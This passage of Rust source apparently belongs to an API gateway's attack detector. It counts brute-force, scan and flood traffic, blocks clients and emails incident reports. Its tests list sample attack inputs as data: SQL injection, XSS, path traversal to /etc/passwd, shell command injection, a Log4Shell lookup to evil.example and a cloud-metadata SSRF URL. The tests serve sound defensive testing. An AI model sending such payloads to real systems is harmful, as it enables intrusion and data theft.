        let mut shard = lock(&self.clients[shard_of(&client)]);
        if shard.len() >= MAX_CLIENTS_PER_SHARD && !shard.contains_key(&key) {
            shard.retain(|_, c| r.ts_ms.saturating_sub(c.window_start_ms) < window_ms);
            if shard.len() >= MAX_CLIENTS_PER_SHARD {
                // Too many clients at once to count another; the
                // signatures still see its requests.
                return Vec::new();
            }
        }
        let c = shard.entry(key).or_default();
        if r.ts_ms.saturating_sub(c.window_start_ms) >= window_ms {
            *c = Counts {
                window_start_ms: r.ts_ms,
                ..Counts::default()
            };
        }
        c.requests += 1;
        let failed = matches!(r.status, 401 | 403);
        let missing = r.status == 404;
        if failed {
            c.auth_failed += 1;
        }
        if missing {
            c.not_found += 1;
        }
        let window = window_text(cfg.window_secs);
        let mut out = Vec::new();
        for (i, (on, limit, n, attack, what)) in [
            (
                failed,
                cfg.brute_force,
                c.auth_failed,
                Attack::BruteForce,
                "auth failures",
            ),
            (
                missing,
                cfg.scan,
                c.not_found,
                Attack::Scanning,
                "requests for missing paths",
            ),
            (true, cfg.flood, c.requests, Attack::Flood, "requests"),
        ]
        .into_iter()
        .enumerate()
        {
            if !on || limit == 0 || n < limit {
                continue;
            }
            if c.reported[i] {
                // Already an incident this window: one more request in it.
                out.push(Breach {
                    attack,
                    hits: 1,
                    detail: String::new(),
                });
            } else {
                c.reported[i] = true;
                out.push(Breach {
                    attack,
                    hits: n,
                    detail: format!("{n} {what} in {window}"),
                });
            }
        }
        out
    }

    fn record(&self, r: &Seen, attack: Attack, hits: u64, detail: String, until: Option<u64>) {
        self.totals[attack as usize].fetch_add(hits, Ordering::Relaxed);
        let key = (client_key(r.ip), attack);
        let route = r.route.unwrap_or("-");
        let passed = attack.in_request() && (200..300).contains(&r.status);
        let example = || Example {
            method: shown(r.method, 16),
            target: if r.query.is_empty() {
                shown(r.path, 300)
            } else {
                shown(&format!("{}?{}", r.path, r.query), 300)
            },
            user_agent: shown(r.user_agent, 160),
            status: r.status,
            matched: shown(&detail, 120),
        };
        let mut incidents = lock(&self.incidents);
        if let Some(i) = incidents.get_mut(&key) {
            i.hits += hits;
            if until.is_some() {
                i.blocked_until = until;
            }
            i.last_seen = r.ts_ms.max(i.last_seen);
            if i.routes.len() < 5 && !i.routes.iter().any(|x| x == route) {
                i.routes.push(route.to_string());
            }
            // Keep an example of a request that got through, the more
            // worrying kind.
            if passed && !i.passed {
                i.passed = true;
                i.example = example();
            } else if !detail.is_empty() && !attack.in_request() {
                i.example = example();
            }
            return;
        }
        if incidents.len() >= MAX_INCIDENTS
            && let Some(oldest) = incidents
                .iter()
                .min_by_key(|(_, i)| i.last_seen)
                .map(|(k, _)| *k)
        {
            incidents.remove(&oldest);
        }
        let incident = Incident {
            client_ip: r.ip,
            attack,
            first_seen: r.ts_ms,
            last_seen: r.ts_ms,
            hits,
            routes: vec![route.to_string()],
            example: example(),
            passed,
            blocked_until: until,
            reported_hits: 0,
            last_email_ms: 0,
        };
        log_incident(&incident);
        incidents.insert(key, incident);
    }

    /// Forgets incidents quiet for a day.
    pub fn prune(&self, now_ms: u64) {
        {
            let mut b = lock(&self.blocked);
            b.retain(|_, list| {
                list.retain(|x| x.until > now_ms);
                !list.is_empty()
            });
            self.recount(&b);
        }
        lock(&self.incidents).retain(|_, i| now_ms.saturating_sub(i.last_seen) < FORGET_AFTER_MS);
    }

    /// Takes the incidents to report now: every new one, and with
    /// `repeat_minutes`, ones that went on since they were last reported
    /// that long ago. Marks them reported.
    pub fn due(&self, now_ms: u64, repeat_minutes: u64) -> Vec<Report> {
        let mut out = Vec::new();
        for i in lock(&self.incidents).values_mut() {
            let first = i.reported_hits == 0;
            let again = repeat_minutes > 0
                && i.hits > i.reported_hits
                && now_ms.saturating_sub(i.last_email_ms) >= repeat_minutes * 60_000;
            if first || again {
                out.push(Report {
                    incident: i.clone(),
                    new_hits: i.hits - i.reported_hits,
                    first,
                });
                i.reported_hits = i.hits;
                i.last_email_ms = now_ms;
            }
        }
        out.sort_by(|a, b| {
            (a.incident.attack.rank(), std::cmp::Reverse(a.new_hits))
                .cmp(&(b.incident.attack.rank(), std::cmp::Reverse(b.new_hits)))
        });
        out
    }

    fn set_last_email(&self, at: u64, incidents: usize, delivery: &str) {
        *lock(&self.last_email) = LastEmail {
            at: Some(at),
            incidents,
            delivery: delivery.to_string(),
        };
    }

    /// Requests seen per kind of attack since the gateway started.
    pub fn totals(&self) -> Vec<(Attack, u64)> {
        ALL.iter()
            .map(|a| (*a, self.totals[*a as usize].load(Ordering::Relaxed)))
            .collect()
    }

    /// The dashboard's view: settings, totals and incidents, most recent
    /// first.
    pub fn view(
        &self,
        cfg: Option<&AttacksConfig>,
        enabled: bool,
        email: bool,
    ) -> serde_json::Value {
        let mut list: Vec<Incident> = lock(&self.incidents).values().cloned().collect();
        let count = list.len();
        list.sort_by_key(|i| std::cmp::Reverse(i.last_seen));
        list.truncate(VIEW_LIST);
        let kinds: Vec<serde_json::Value> = ALL
            .iter()
            .map(|a| {
                serde_json::json!({
                    "attack": a,
                    "name": a.name(),
                    "severity": a.severity(),
                    "advice": a.advice(),
                    "requests": self.totals[*a as usize].load(Ordering::Relaxed),
                })
            })
            .collect();
        serde_json::json!({
            "enabled": enabled,
            "settings": cfg,
            "email": email,
            "kinds": kinds,
            "incident_count": count,
            "incidents": list,
            "last_email": *lock(&self.last_email),
            "blocked": self.blocked_list(crate::access_log::now_ms()),
        })
    }
}

fn window_text(secs: u64) -> String {
    match secs {
        s if s % 3600 == 0 => format!("{} h", s / 3600),
        s if s % 60 == 0 => format!("{} min", s / 60),
        s => format!("{s} s"),
    }
}

/// Whether attack detection may block this address: never loopback, an
/// unspecified address or a trusted proxy, which would cut off everyone
/// behind it.
fn may_block(ip: IpAddr, trusted: &[Block]) -> bool {
    let ip = ip.to_canonical();
    !ip.is_loopback() && !ip.is_unspecified() && !trusted.iter().any(|b| b.contains(ip))
}

/// One JSON line on stdout when a client is blocked.
fn log_block(b: &Blocked) {
    use std::io::Write;
    let line = serde_json::json!({
        "ts": crate::access_log::now_rfc3339(),
        "kind": "attack_block",
        "client_ip": b.client_ip,
        "attack": b.attack,
        "reason": b.reason,
        "until": crate::access_log::format_unix_millis(b.until as i64),
    });
    let _ = writeln!(std::io::stdout().lock(), "{line}");
}

/// One JSON line on stdout when a client starts an attack of a new kind.
fn log_incident(i: &Incident) {
    use std::io::Write;
    let line = serde_json::json!({
        "ts": crate::access_log::now_rfc3339(),
        "kind": "attack",
        "attack": i.attack,
        "severity": i.attack.severity(),
        "client_ip": i.client_ip,
        "route": i.routes.first(),
        "method": i.example.method,
        "target": i.example.target,
        "status": i.example.status,
        "matched": i.example.matched,
    });
    let _ = writeln!(std::io::stdout().lock(), "{line}");
}

// ---- email -----------------------------------------------------------------

/// The email for a batch of reports.
pub fn email_for(prefix: &str, reports: &[Report], gateway: &str) -> crate::smtp::Message {
    let ts = |ms: u64| crate::access_log::format_unix_millis(ms as i64);
    let clients: std::collections::BTreeSet<IpAddr> =
        reports.iter().map(|r| r.incident.client_ip).collect();
    let subject = match reports {
        [r] => {
            let i = &r.incident;
            let on = match i.routes.as_slice() {
                [one] if one != "-" => format!(" on route {one}"),
                _ => String::new(),
            };
            let word = if r.first { "ATTACK" } else { "ATTACK GOING ON" };
            format!(
                "{prefix} {word}: {} from {}{on}",
                i.attack.name(),
                i.client_ip
            )
        }
        _ => {
            let mut names: Vec<&str> = Vec::new();
            for r in reports {
                let n = r.incident.attack.name();
                if !names.contains(&n) {
                    names.push(n);
                }
            }
            let more = names.len().saturating_sub(3);
            names.truncate(3);
            let mut list = names.join(", ");
            if more > 0 {
                list.push_str(&format!(" and {more} more"));
            }
            format!(
                "{prefix} ATTACKS: {} from {} {} ({list})",
                reports.len(),
                clients.len(),
                if clients.len() == 1 {
                    "client"
                } else {
                    "clients"
                },
            )
        }
    };
    let mut body = String::from(
        "Dwarpal saw traffic that looks like attacks on your APIs.\n\
         Detection only watches: these requests were handled as usual, so\n\
         where it says an upstream answered 2xx, check that upstream.\n\n",
    );
    for (n, r) in reports.iter().take(EMAIL_LIST).enumerate() {
        let i = &r.incident;
        let e = &i.example;
        body.push_str(&format!(
            "{}. {} from {} (severity {})\n",
            n + 1,
            i.attack.name(),
            i.client_ip,
            i.attack.severity()
        ));
        let seen = if r.first {
            format!(
                "{} {} from {} to {}",
                i.hits,
                if i.hits == 1 { "request" } else { "requests" },
                ts(i.first_seen),
                ts(i.last_seen)
            )
        } else {
            format!(
                "{} more requests, {} in all since {}; latest {}",
                r.new_hits,
                i.hits,
                ts(i.first_seen),
                ts(i.last_seen)
            )
        };
        let mut rows = vec![
            ("Seen", seen),
            ("Routes", i.routes.join(", ")),
            ("Example", format!("{} {}", e.method, e.target)),
            ("Answered", e.status.to_string()),
        ];
        if !e.matched.is_empty() {
            rows.push(("Why", e.matched.clone()));
        }
        if !e.user_agent.is_empty() {
            rows.push(("User agent", e.user_agent.clone()));
        }
        if i.passed {
            rows.push((
                "Warning",
                "the upstream answered 2xx to a request carrying this attack".to_string(),
            ));
        }
        if let Some(until) = i.blocked_until {
            rows.push(("Blocked", format!("refused with 403 until {}", ts(until))));
        }
        rows.push(("What to do", i.attack.advice().to_string()));
        for (k, v) in rows {
            body.push_str(&format!("   {:<12} {v}\n", format!("{k}:")));
        }
        body.push('\n');
    }
    if reports.len() > EMAIL_LIST {
        body.push_str(&format!(
            "... and {} more. See the Security tab for every one.\n\n",
            reports.len() - EMAIL_LIST
        ));
    }
    body.push_str(&format!("Gateway: {gateway}\n"));
    body.push_str("See the Security tab of the Dwarpal admin dashboard for every attack seen.\n");
    crate::smtp::Message { subject, body }
}

/// How long to wait before each try at sending.
const TRIES: [Duration; 3] = [
    Duration::ZERO,
    Duration::from_secs(10),
    Duration::from_secs(60),
];

/// Background service that emails new attacks, batched.
pub struct AttackService {
    pub shared: Arc<Shared>,
}

#[async_trait]
impl BackgroundService for AttackService {
    async fn start(&self, mut shutdown: ShutdownWatch) {
        let mut last_sent_ms: u64 = 0;
        loop {
            self.tick(&mut last_sent_ms).await;
            tokio::select! {
                _ = shutdown.changed() => return,
                _ = tokio::time::sleep(Duration::from_secs(5)) => {}
            }
        }
    }
}

impl AttackService {
    async fn tick(&self, last_sent_ms: &mut u64) {
        let rt = self.shared.current();
        if !rt.attacks_anywhere() {
            return;
        }
        let alerts = rt.cfg.alerts.as_ref();
        let cfg = alerts.and_then(|a| a.attacks.clone()).unwrap_or_default();
        let now = crate::access_log::now_ms();
        let det = &self.shared.attacks;
        det.prune(now);
        if now.saturating_sub(*last_sent_ms) < cfg.email_every_secs * 1000 {
            return;
        }
        let reports = det.due(now, cfg.repeat_minutes);
        if reports.is_empty() {
            return;
        }
        *last_sent_ms = now;
        let Some(email) = alerts.and_then(|a| a.email.clone()) else {
            det.set_last_email(now, reports.len(), "log only");
            return;
        };
        let msg = email_for(
            &email.subject_prefix,
            &reports,
            &crate::alerts::gateway_name(&rt.cfg.server.listen),
        );
        det.set_last_email(now, reports.len(), "sending");
        let mut outcome = String::new();
        for wait in TRIES {
            tokio::time::sleep(wait).await;
            match crate::alerts::deliver(email.clone(), msg.clone()).await {
                Ok(done) => {
                    outcome = done;
                    break;
                }
                Err(m) => {
                    eprintln!("dwarpal: cannot email attack report: {m}");
                    outcome = format!("failed: {m}");
                }
            }
        }
        det.set_last_email(now, reports.len(), &outcome);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pol() -> AttackPolicy {
        crate::policy::Effective::default().attacks
    }

    fn seen<'a>(path: &'a str, query: &'a str) -> Seen<'a> {
        Seen {
            ts_ms: 1_000,
            ip: "203.0.113.7".parse().unwrap(),
            method: "GET",
            path,
            query,
            user_agent: "Mozilla/5.0",
            referer: "",
            route: Some("orders"),
            status: 200,
            outcome: "proxied",
            cross_site: false,
            block_in: None,
        }
    }

    fn kind(path: &str, query: &str) -> Option<Attack> {
        inspect(&seen(path, query)).map(|(a, _)| a)
    }

    #[test]
    fn finds_common_attacks() {
        use Attack::*;
        for (path, query, want) in [
            ("/orders", "id=1'%20OR%20'1'%3D'1", SqlInjection),
            (
                "/orders",
                "id=1+UNION/**/SELECT+password+FROM+users",
                SqlInjection,
            ),
            ("/orders", "id=1%2527%2520or%25201%253D1", SqlInjection),
            ("/orders", "q=1;WAITFOR DELAY '0:0:5'", SqlInjection),
            ("/search", "q=%3Cscript%3Ealert(1)%3C/script%3E", Xss),
            ("/search", "q=<img src=x OnError = alert(1)>", Xss),
            ("/search", "q=&lt;svg/onload=confirm(1)&gt;", Xss),
            ("/files", "name=..%2F..%2F..%2Fetc%2Fpasswd", PathTraversal),
            ("/files/..%5c..%5cwindows/win.ini", "", PathTraversal),
            ("/files", "name=report.pdf%00.txt", PathTraversal),
            (
                "/ping",
                "host=127.0.0.1;%20cat%20/etc/passwd",
                CommandInjection,
            ),
            ("/ping", "host=$(whoami)", CommandInjection),
            ("/api", "x=${jndi:ldap://evil.example/a}", Log4shell),
            (
                "/fetch",
                "url=http://169.254.169.254/latest/meta-data/",
                Ssrf,
            ),
            ("/.env", "", SensitiveFiles),
            ("/app/.git/config", "", SensitiveFiles),
            ("/backup/db.sql", "", SensitiveFiles),
        ] {
            assert_eq!(kind(path, query), Some(want), "{path}?{query}");
        }
    }

    #[test]
    fn plain_requests_pass() {
        for (path, query) in [
            ("/orders/42", "page=2&sort=created_at"),
            ("/search", "q=union+station+selection"),
            ("/search", "q=rock+%26+roll"),
            ("/users", "name=O%27Neil"),
            ("/docs/api.v2.json", ""),
            ("/login", "next=%2Fdashboard%3Ftab%3D1"),
            (
                "/oauth/callback",
                "redirect_uri=http%3A%2F%2Flocalhost%3A3000%2Fcb",
            ),
            ("/environment", ""),
            ("/files/report-2026.pdf", ""),
            ("/wp-admin/edit.php", ""),
            ("/search", "q=sleep+well+tonight"),
            ("/notes", "text=price+-+discount%3D10"),
        ] {
            assert_eq!(kind(path, query), None, "{path}?{query}");
        }
    }

    #[test]
    fn probes_count_only_without_a_route() {
        let mut s = seen("/wp-login.php", "");
        assert_eq!(inspect(&s), None);
        s.outcome = "no_route";
        s.status = 404;
        assert_eq!(inspect(&s).map(|x| x.0), Some(Attack::SensitiveFiles));
    }

    #[test]
    fn headers_are_inspected() {
        let mut s = seen("/", "");
        s.user_agent = "sqlmap/1.7.2#stable (https://sqlmap.org)";
        assert_eq!(inspect(&s).map(|x| x.0), Some(Attack::ScannerTool));
        s.user_agent = "${jndi:ldap://x.example/a}";
        assert_eq!(inspect(&s).map(|x| x.0), Some(Attack::Log4shell));
        s.user_agent = "Mozilla/5.0";
        s.referer = "${${lower:j}ndi:rmi://x}";
        assert_eq!(inspect(&s).map(|x| x.0), Some(Attack::Log4shell));
    }

    #[test]
    fn bot_refusals_are_a_signal() {
        let mut s = seen("/api", "");
        s.user_agent = "MyCrawler/1.0";
        assert_eq!(inspect(&s), None);
        s.status = 403;
        s.outcome = crate::bots::ERROR;
        assert_eq!(inspect(&s), Some((Attack::ScannerTool, BOT_RULES)));
        // A known tool's own name still shows first.
        s.user_agent = "sqlmap/1.8";
        assert_eq!(inspect(&s), Some((Attack::ScannerTool, "sqlmap")));
        // No agent at all is not one.
        s.user_agent = "";
        assert_eq!(inspect(&s), None);
    }

    #[test]
    fn brute_force_from_one_client() {
        let cfg = AttackPolicy {
            brute_force: 5,
            ..pol()
        };
        let d = Detector::default();
        let mut s = seen("/login", "");
        s.status = 401;
        for n in 0..12u64 {
            s.ts_ms = 1_000 + n * 100;
            d.observe(&cfg, None, &[], &[], &s);
        }
        // Another client stays under the limit.
        s.ip = "198.51.100.1".parse().unwrap();
        d.observe(&cfg, None, &[], &[], &s);
        let due = d.due(10_000, 60);
        assert_eq!(due.len(), 1);
        let i = &due[0].incident;
        assert_eq!((i.attack, i.hits), (Attack::BruteForce, 12));
        assert_eq!(i.example.matched, "5 auth failures in 1 min");
        assert!(d.due(10_000, 60).is_empty(), "reported once");
        // A new window that crosses again is the same incident.
        s.ip = "203.0.113.7".parse().unwrap();
        for n in 0..5u64 {
            s.ts_ms = 100_000 + n;
            d.observe(&cfg, None, &[], &[], &s);
        }
        assert!(d.due(100_000, 60).is_empty(), "too soon to repeat");
        let again = d.due(10_000 + 3_600_000, 60);
        assert_eq!(again.len(), 1);
        assert!(!again[0].first);
        assert_eq!(again[0].new_hits, 5);
    }

    #[test]
    fn ignored_clients_are_skipped() {
        let d = Detector::default();
        let ignore = [Block::parse("203.0.113.0/24").unwrap()];
        d.observe(&pol(), None, &ignore, &[], &seen("/.env", ""));
        assert!(d.due(2_000, 0).is_empty());
        d.observe(&pol(), None, &[], &[], &seen("/.env", ""));
        assert_eq!(d.due(2_000, 0).len(), 1);
    }

    #[test]
    fn email_lists_each_attack() {
        let d = Detector::default();
        let mut s = seen("/orders", "id=1'+or+'1'='1");
        d.observe(&pol(), None, &[], &[], &s);
        s.ip = "198.51.100.9".parse().unwrap();
        s.status = 404;
        s.outcome = "no_route";
        s.route = None;
        s.path = "/.git/config";
        s.query = "";
        d.observe(&pol(), None, &[], &[], &s);
        let reports = d.due(5_000, 0);
        let one = email_for("[dwarpal]", &reports[..1], "gw");
        assert_eq!(
            one.subject,
            "[dwarpal] ATTACK: SQL injection from 203.0.113.7 on route orders"
        );
        assert!(one.body.contains("Warning:"), "{}", one.body);
        let m = email_for("[dwarpal]", &reports, "gw");
        assert_eq!(
            m.subject,
            "[dwarpal] ATTACKS: 2 from 2 clients (SQL injection, Probe for secret files)"
        );
        assert!(
            m.body
                .contains("1. SQL injection from 203.0.113.7 (severity high)")
        );
        assert!(
            m.body
                .contains("2. Probe for secret files from 198.51.100.9")
        );
        assert!(
            m.body.contains("Example:     GET /.git/config"),
            "{}",
            m.body
        );
    }

    #[test]
    fn attacks_block_their_client() {
        use crate::policy::BlockRule;
        let cfg = AttackPolicy {
            block: BlockRule::High,
            block_minutes: 10,
            ..pol()
        };
        let d = Detector::default();
        // Medium severity: reported, not blocked.
        d.observe(&cfg, None, &[], &[], &seen("/.env", ""));
        assert_eq!(
            d.blocked_for("203.0.113.7".parse().unwrap(), "", 2_000),
            None
        );
        let ip: IpAddr = "203.0.113.7".parse().unwrap();
        // One match is reported; it takes a few in a window to block.
        for n in 1..=SIGNATURE_HITS_TO_BLOCK {
            assert_eq!(d.blocked_for(ip, "", 2_000), None, "after {n}");
            d.observe(&cfg, None, &[], &[], &seen("/orders", "id=1'+or+'1'='1"));
        }
        assert_eq!(d.blocked_for(ip, "", 2_000), Some(599));
        assert_eq!(d.blocked_list(2_000)[0].refused, 1);
        assert_eq!(d.blocked_list(2_000)[0].attack, Some(Attack::SqlInjection));
        let due = d.due(2_000, 0);
        let sqli = due
            .iter()
            .find(|r| r.incident.attack == Attack::SqlInjection)
            .unwrap();
        assert_eq!(sqli.incident.blocked_until, Some(601_000));
        let m = email_for("[dwarpal]", &due, "gw");
        assert!(
            m.body.contains("Blocked:     refused with 403 until"),
            "{}",
            m.body
        );
        // It runs out, and can be lifted early.
        assert_eq!(d.blocked_for(ip, "", 601_000), None);
        d.block(ip, 700_000, 5, None, "by hand".into(), None);
        assert!(d.unblock(ip));
        assert_eq!(d.blocked_for(ip, "", 700_001), None);
        assert_eq!(d.blocked_now(), 0);
    }

    #[test]
    fn other_sites_cannot_get_visitors_blocked() {
        use crate::policy::BlockRule;
        let cfg = AttackPolicy {
            block: BlockRule::All,
            flood: 2,
            ..pol()
        };
        let d = Detector::default();
        let mut s = seen("/orders", "id=1'+or+'1'='1");
        s.cross_site = true;
        for _ in 0..10 {
            d.observe(&cfg, None, &[], &[], &s);
        }
        assert_eq!(d.blocked_now(), 0);
        assert!(!d.due(2_000, 0).is_empty(), "still reported");
    }

    #[test]
    fn a_projects_own_policy_blocks_only_on_its_routes() {
        use crate::policy::BlockRule;
        let cfg = AttackPolicy {
            block: BlockRule::All,
            ..pol()
        };
        let d = Detector::default();
        let mut s = seen("/orders", "id=1'+or+'1'='1");
        s.block_in = Some("pay");
        for _ in 0..SIGNATURE_HITS_TO_BLOCK {
            d.observe(&cfg, Some(0), &[], &[], &s);
        }
        let ip = s.ip;
        assert!(d.blocked_for(ip, "pay", 2_000).is_some());
        assert_eq!(d.blocked_for(ip, "web", 2_000), None);
        assert_eq!(d.blocked_for(ip, "", 2_000), None);
        assert_eq!(d.blocked_list(2_000)[0].project.as_deref(), Some("pay"));
        // A block from the dashboard is everywhere.
        d.block(ip, 2_000, 5, None, "by hand".into(), None);
        assert!(d.blocked_for(ip, "web", 2_001).is_some());
    }

    #[test]
    fn proxies_and_loopback_are_never_blocked() {
        use crate::policy::BlockRule;
        let cfg = AttackPolicy {
            block: BlockRule::All,
            ..pol()
        };
        let d = Detector::default();
        let trusted = [Block::parse("203.0.113.0/24").unwrap()];
        d.observe(
            &cfg,
            None,
            &[],
            &trusted,
            &seen("/orders", "id=1'+or+'1'='1"),
        );
        let mut s = seen("/orders", "id=1'+or+'1'='1");
        s.ip = "::1".parse().unwrap();
        for _ in 0..SIGNATURE_HITS_TO_BLOCK {
            d.observe(&cfg, None, &[], &[], &s);
        }
        assert_eq!(d.blocked_now(), 0);
        assert_eq!(d.due(2_000, 0).len(), 2, "still reported");
        // An IPv6 client is blocked by its /64.
        for i in 0..SIGNATURE_HITS_TO_BLOCK {
            s.ip = format!("2001:db8::{}", i + 1).parse().unwrap();
            d.observe(&cfg, None, &[], &[], &s);
        }
        assert!(
            d.blocked_for("2001:db8::ffff".parse().unwrap(), "", 2_000)
                .is_some()
        );
    }

    #[test]
    fn control_characters_are_shown_escaped() {
        assert_eq!(shown("a\r\nb", 10), "a\\x0d\\x0ab");
        assert_eq!(shown("abcdef", 3), "abc…");
    }
}
#[cfg(test)]
mod timing {
    #[test]
    #[ignore]
    fn cost() {
        let d = super::Detector::default();
        let cfg = crate::policy::Effective::default().attacks;
        let s = super::Seen {
            ts_ms: 1,
            ip: "203.0.113.7".parse().unwrap(),
            method: "GET",
            path: "/orders/42/items",
            query: "page=2&sort=created_at&q=blue%20shoes",
            user_agent: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36",
            referer: "https://shop.example.com/cart",
            route: Some("orders"),
            status: 200,
            outcome: "proxied",
            cross_site: false,
            block_in: None,
        };
        let n = 200_000;
        let t = std::time::Instant::now();
        for i in 0..n {
            let mut x = s;
            x.ts_ms = i;
            d.observe(&cfg, None, &[], &[], &x);
        }
        eprintln!("per request: {:?}", t.elapsed() / n as u32);
        let t = std::time::Instant::now();
        for _ in 0..n {
            std::hint::black_box(super::inspect(&s));
        }
        eprintln!("signatures only: {:?}", t.elapsed() / n as u32);
    }
}
